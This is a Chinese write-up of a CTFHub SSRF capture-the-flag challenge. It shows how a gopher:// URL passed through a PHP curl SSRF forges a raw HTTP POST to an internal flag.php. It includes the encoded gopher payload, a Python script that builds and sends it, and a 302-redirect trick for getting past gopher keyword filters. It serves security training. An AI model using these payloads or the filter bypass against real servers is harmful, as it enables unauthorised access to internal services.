# POST 请求

- **原理**：`gopher://` 协议可以完全控制 TCP 连接发送的原始字节，SSRF 中若 curl 支持 gopher，即可用它伪造任意协议的请求，包括完整的 HTTP POST 报文，突破「SSRF 默认只能发 GET」的限制。
- **条件**：SSRF 由 PHP 的 curl 实现，支持 gopher 协议并可跟踪 302 跳转。
- **适用场景**：目标内网服务（如 `flag.php`）只接受 POST 请求，普通 SSRF 的 GET 方式无法触发，需要借助 gopher 构造 POST 报文。

## 题目信息

- **分类**：Web → SSRF → POST 请求
- **题目提示**：发一个 HTTP POST 请求；SSRF 用 PHP 的 curl 实现，并且会跟踪 302 跳转。
- **目标**：让服务器本地的 `flag.php` 收到一个带正确 key 的 POST 请求，拿到 flag。

## 环境探测

1. **找 SSRF 入口**：直接访问首页会 302 跳到 `/?url=_`，漏洞参数是 `url`，服务器会用 curl 去请求 `url` 里的地址。

   ```http
   http://.../?url=<要服务器去访问的地址>
   ```

2. **查看 `flag.php`**：访问 `?url=http://127.0.0.1/flag.php`，返回一个表单：

   ```html
   <form action="/flag.php" method="post">
   <input type="text" name="key">
   </form>
   ```

   关键信息：`flag.php` 需要 POST 一个 `key` 参数；key 的值在页面注释中泄露（形如 32 位十六进制串）。

3. **难点**：SSRF 里的 curl 默认发 GET，而 `flag.php` 要 POST，需要想办法让服务器帮忙发 POST。

## 核心原理：gopher:// 协议

做法：

1. 构造一个带 key 的原始 HTTP POST 请求报文；
2. 把整个报文按 URL 编码成 `%xx` 形式；
3. 拼到 `gopher://127.0.0.1:80/_` 后面；
4. 塞进 `?url=` 让服务器去请求。

curl 连到 `127.0.0.1:80` 后，会把构造的报文原样发出去，`flag.php` 就收到了 POST。

> 注意：`Content-Length` 必须与实际请求体长度一致（`key=` + 32 位 key = 36），写错会导致请求体被截断。

## 解题步骤

### 1. 拿到 key

访问 `?url=http://127.0.0.1/flag.php`，从页面注释里读出 key（32 位十六进制串）。

### 2. 构造原始 POST 报文

```http
POST /flag.php HTTP/1.1
Host: 127.0.0.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 36
Connection: close

key=<32位key>
```

注意空一行后再写请求体。

### 3. URL 编码后拼成 gopher URL

把上面整个报文的每个字符转成 `%xx`（`\r\n` → `%0d%0a`，空格 → `%20`），拼成：

```text
gopher://127.0.0.1:80/_POST%20/flag.php%20HTTP/1.1%0d%0aHost%3a%20127.0.0.1%0d%0aContent-Type%3a%20application/x-www-form-urlencoded%0d%0aContent-Length%3a%2036%0d%0aConnection%3a%20close%0d%0a%0d%0akey%3d<32位key>
```

### 4. 通过 SSRF 触发

```text
?url=gopher://127.0.0.1:80/_<上面编码后的报文>
```

页面会返回 `flag.php` 的完整 HTTP 响应，里面即包含 flag。

## 一键生成 payload 的脚本

手动编码容易出错，用 Python 自动生成：

```python
import urllib.request, urllib.parse

BASE = 'http://challenge-xxx.sandbox.ctfhub.com:10800/'
key = '<32位key>'   # 换成你环境里的 key

body = 'key=' + key
raw = ('POST /flag.php HTTP/1.1\r\n'
       'Host: 127.0.0.1\r\n'
       'Content-Type: application/x-www-form-urlencoded\r\n'
       'Content-Length: %d\r\n' % len(body) +
       'Connection: close\r\n\r\n' + body)

gopher = 'gopher://127.0.0.1:80/_' + urllib.parse.quote(raw, safe='')
url = BASE + '?url=' + urllib.parse.quote(gopher, safe='')

print(urllib.request.urlopen(url, timeout=15).read().decode())
```

## 备选方案：302 跳转（gopher 被拦时）

题目提到「会跟踪 302 跳转」，这是备用路线：

1. 在自己控制的服务器上放一个 302 跳转页面，`Location` 指向上面的 gopher URL；
2. 让 SSRF 访问这个跳转页：`?url=http://你的服务器/redirect.php`；
3. curl 跟随 302 跳到 gopher，等效于直接发 gopher。

原理：有些环境会过滤 URL 里的 `gopher://` 关键字，先访问一个正常的 http 地址、再由它 302 到 gopher，即可绕过关键字检查（curl 的自动跟随不会再次校验协议）。

## 考点总结

1. **SSRF 找入口**：get 参数里的 `url`。
2. **信息泄露**：debug 注释里给出 key。
3. **gopher 打内网**：用 gopher 协议伪造 POST 请求，突破「SSRF 只能发 GET」的限制。
4. **细节**：`Content-Length` 必须和实际请求体长度一致。
5. **302 绕过**：协议被过滤时，用跳转中转。

- **Flag**：`________`
